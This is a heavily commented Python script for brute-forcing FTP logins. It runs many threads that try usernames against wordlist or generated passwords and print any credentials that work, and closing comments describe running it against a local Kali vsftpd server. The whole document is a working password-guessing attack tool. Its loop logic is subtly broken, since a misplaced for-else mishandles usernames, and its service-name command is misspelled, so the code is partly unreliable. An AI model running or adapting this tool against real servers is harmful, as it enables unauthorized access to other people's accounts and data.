# Imports the ftplib module, which provides tools to implement FTP clients. It allows you to connect to an FTP server, log in, and perform various operations like uploading and downloading files.
import ftplib
from threading import Thread
import queue
from colorama import init, Fore
import sys
import argparse
import itertools
import string

q = queue.Queue()

# Defines the connect_ftp function, which will be executed by each thread.
def connect_ftp(host, port, q):
    
    # Starts an infinite loop to continuously retrieve username-password pairs from the queue and attempt to connect to the FTP server.
    while True:
        # Retrieves a username-password pair from the queue.
        user, password = q.get()
        try:
            # Creates an instance of an FTP server.
            with ftplib.FTP() as server:
                 # Prints the password currently being tried.
                 print(f"[!] Trying: {password}")
                 # Connects to the FTP server using the specified host and port, with a timeout of 5 seconds.
                 server.connect(host, port, timeout=5)
                 # Attempts to log in to the FTP server with the specified username and the current password.
                 server.login(user, password)
                 print(f"{Fore.GREEN}[+] Found credentials: ")
                 # Prints the host information.
                 print(f"\tHost: {host}")
                 # Prints the username.
                 print(f"\tUser: {user}")
                 # Prints the password and resets the color back to default.
                 print(f"\tPassword: {password}{Fore.RESET}")
                    # Acquires the queue's mutex to safely clear the queue and notify all waiting threads.
                 with q.mutex:
                    # Clears the queue to stop other threads from processing.
                    q.queue.clear()
                    # Notifies all waiting threads that the queue is empty.
                    q.all_tasks_done.notify_all()
                    # Resets the count of unfinished tasks in the queue.
                    q.unfinished_tasks = 0
        # Catches the error_perm exception, which indicates a login failure due to incorrect credentials.
        except ftplib.error_perm:
            # If an error_perm exception occurs, the code does nothing and continues to the next iteration of the loop.
            pass
        # Catches any other exceptions that occur during the process.
        except Exception as e:
            # Prints an error message in red.
            print(f"{Fore.RED}[-] Error: {str(e)}")
        finally:
            # Indicates that the current task (username-password attempt) is complete
            q.task_done()

# Defines a function that loads lines from a specified file.
def load_lines(file_path):
    # Opens the specified file in read mode.
    with open(file_path, "r") as file:
        # Reads all lines from the file and splits them into a list.
        lines = file.read().splitlines()
    # Returns the list of lines
    return lines

# Defines a generator function that yields passwords of varying lengths.
def generate_passwords(min_length, max_length, chars):
    # Loops through each length from min_length to max_length.
    for length in range(min_length, max_length + 1):
        # Generates all possible combinations of the given characters for the current length.
        for password in itertools.product(chars, repeat=length):
            # Yields each generated password as a string.
            yield "".join(password)

def main():
    parser = argparse.ArgumentParser(description="FTP Brute Force.")
    parser.add_argument("--host", type=str, required=True, help="FTP server host or IP.")
    # Adds an argument for the FTP server port, defaulting to 21.
    parser.add_argument("--port", type=int, default=21, help="FTP server port. Default is 21.")
    parser.add_argument("-t", "--threads", type=int, default=30, help="Number of threads to use.")
    parser.add_argument("-u", "--user", type=str, help="A single username.")
    parser.add_argument("-U", "--userlist", type=str, help="Path to the usernames list.")
    parser.add_argument("-w", "--wordlist", type=str, help="Path to the passwords list.")
    # Adds a flag to generate passwords on the fly.
    parser.add_argument("-g", "--generate", action="store_true", help="Generate passwords on the fly.")
    parser.add_argument("--min_length", type=int, help="Minimum length for password generation.", default=1)
    parser.add_argument("--max_length", type=int, help="Maximum length for password generation.", default=4)
    # Adds an argument for the character set used in password generation, defaulting to letters and digits.
    parser.add_argument("-c", "--chars", type=str, help="Characters to use for password generation.", default=string.ascii_letters + string.digits)

    args = parser.parse_args()

    host = args.host
    port = args.port
    n_threads = args.threads

    # Checks if neither a single username nor a userlist is provided.
    if not args.user and not args.userlist:
        print("Please provide a single username or a usernames file.")
        # Exits the script with an error code.
        sys.exit() 
    # Checks if a userlist file is provided.
    if args.userlist:
        # Loads the usernames from the file.
        users = load_lines(args.userlist)
    # If a single username is provided.
    else:
        # Uses the single username.
        users = [args.user]

    # If a wordlist is used.
    if args.wordlist:
        # Loads the passwords from the file.
        passwords = load_lines(args.wordlist)
    elif args.generate:
        # Generates passwords on the fly.
        passwords = generate_passwords(args.min_length, args.max_length, args.chars)
    # If neither a wordlist nor password generation is specified.
    else:
        print('Please provide a wordlist file or specify to generate passwords.') # Prints an error message.
        sys.exit(1)

    # If a wordlist is used.
    if args.wordlist:
        # Prints the number of usernames to try.
        print(f"[+] Usernames to try: {len(users)}")
        # Prints the number of passwords to try.
        print(f"[+] Passwords to try: {len(passwords)}")
    else:
         # Prints the number of usernames to try.
        print(f"[+] Usernames to try: {len(users)}")
        # Prints the number of passwords to try.
        print(f"[+] Generating passwords on the fly.")
    
    #  Iterates over the list of usernames.
    for user in users:
        if args.wordlist:
            # Iterates over the list of passwords.
            for password in passwords:
                q.put((user, password))
    # If passwords are generated on the fly.
    else:
        # Iterates over the generated passwords.
        for password in passwords:
            # Puts the username-password pair into the queue.
            q.put((user, password))
    
    # Creates the specified number of threads. Default = 30
    for _ in range(n_threads):
        # Creates a new thread to execute the connect_ftp function.
        thread = Thread(target=connect_ftp, args=(host, port, q))
        # Sets the thread as a daemon thread, meaning it will terminate when the main program exits
        thread.daemon = True
        thread.start()
    
    q.join()

if __name__ == "__main__":
    main()

# To run this, open kali linux and install sudo apt-get install vsftpd, to start, type sudo systemctl start vsfttpd in terminal, then, run the program:
# python3 ftp_brute.py, with specified host, port, and wordlist
# this runs without any errors, unlike SSH, since SSH is more secure
# after running code, go to kali linux, type ftp 192.168.0.64, and you can now login